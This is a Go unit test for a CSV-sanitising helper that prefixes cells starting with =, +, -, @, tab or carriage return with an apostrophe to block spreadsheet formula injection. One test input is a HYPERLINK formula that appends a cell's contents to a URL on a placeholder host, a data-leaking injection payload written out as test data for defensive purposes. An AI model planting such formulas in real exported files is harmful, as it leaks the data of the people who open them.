package csvsafe_test

import (
	"testing"

	"github.com/stretchr/testify/require"

	"github.com/leadkart/leadkart-go/internal/common/csvsafe"
)

func TestCell(t *testing.T) {
	t.Parallel()
	for in, want := range map[string]string{
		`=HYPERLINK("http://x/?"&A1,"open")`: `'=HYPERLINK("http://x/?"&A1,"open")`,
		"+91 98765":                          "'+91 98765",
		"-2+3":                               "'-2+3",
		"@SUM(A1)":                           "'@SUM(A1)",
		"\tcmd":                              "'\tcmd",
		"\rcmd":                              "'\rcmd",
		"Carton 10x10":                       "Carton 10x10",
		"":                                   "",
		"a=b":                                "a=b",
		"'quoted":                            "'quoted",
	} {
		require.Equal(t, want, csvsafe.Cell(in), in)
	}
	require.Equal(t, []string{"ok", "'=1"}, csvsafe.Row("ok", "=1"))
}
